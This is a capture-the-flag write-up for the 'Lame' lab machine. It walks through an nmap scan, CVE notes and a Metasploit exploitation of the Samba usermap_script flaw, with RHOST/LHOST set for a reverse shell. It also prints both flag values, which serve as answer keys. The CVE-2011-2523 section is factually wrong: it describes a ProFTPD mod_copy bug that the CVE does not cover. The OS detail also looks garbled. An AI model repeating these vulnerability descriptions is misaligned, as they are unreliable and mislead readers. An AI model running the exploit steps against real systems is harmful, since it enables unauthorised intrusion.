# Lame Machine
![alt text](assets/lame.png)

## Tools
- Nmap
- Metasploit
## Vulnerability
- CVE-2007-2447:
    - CVSSv2: 6.0 
    - CVSSv3: N/A
## Flags 
- Users Flag 74182d93543d073c4f115481061a6779
- Root FLag f685b7edccad9047d3e6fac2a32df0ff

# Practice
## Scanning
### Command
<pre>
$ nmap -sV -sC -v 10.10.10.3
</pre>
### Results
![alt text](assets/image-1.png)
#### Summary
 - PORT: 21, 22, 139, 445
 - OS: Debian 3.0.20
### Analysis
#### Service
 - FTP: Vuln(CVE-2011-2523)
 - SSH 
 - Samba: Vuln(CVE-2007-2447)
#### CVE
##### CVE-2011-2523
- 🔥 Summary of CVE-2011-2523
Severity: High

    - Affected systems: ProFTPD servers with mod_copy enabled (primarily Unix/Linux-based systems)

    - Remote exploitation: Yes

    - Authentication required: No – can be exploited without logging in (in certain configurations)

    - Vulnerability type: Arbitrary File Write (can lead to Remote Code Execution)

- 🧨 Technical Details
    - CVE-2011-2523 is a vulnerability in the mod_copy module of ProFTPD, a widely used open-source FTP server.

    - The vulnerability arises due to improper handling of the SITE CPFR and SITE CPTO FTP commands, which allow users to copy files on the server.

    - An unauthenticated attacker can abuse these commands to write arbitrary files anywhere on the filesystem where the ProFTPD process has write access.

    - This can be escalated to remote code execution by writing web shells or modifying critical configuration files (e.g., crontab or .ssh/authorized_keys).

- 📚 Reference:
https://nvd.nist.gov/vuln/detail/CVE-2011-2523

#### CVE-2007-2447
- 🔥 Summary of CVE-2007-2447
    - Severity: Critical

    - Affected systems: Samba 3.0.0 to 3.0.24 (Unix/Linux-based servers with Samba)

    - Remote exploitation: Yes

    - Authentication required: No – can be exploited without valid credentials

    - Vulnerability type: Command Injection (Remote Command Execution)

- 🧨 Technical Details
    - CVE-2007-2447 is a command injection vulnerability in Samba, due to improper input sanitization in the username map script configuration.

    - When this feature is enabled, attackers can craft malicious usernames

    - This results in arbitrary command execution on the server, typically with root privileges, depending on the Samba configuration.

    - No authentication is required, making it a very dangerous remote vulnerability, especially in internal networks.

- 📚 Reference:
    https://nvd.nist.gov/vuln/detail/CVE-2007-2447

## Attack
### Start
<pre>
$ msfconsole
$ search CVE-2007-2447
</pre>
#### Results
![alt text](assets/image.png)
### Exploit
<pre>
$ use exploit/multi/samba/usermap_script
$ set RHOST 10.10.10.3
$ set LHOST 10.10.14.27
$ run
</pre>
![alt text](assets/image-2.png)

# Find Flags
- Root Flag: /root/root.txt
- User FLag: /home/makis/user.txt
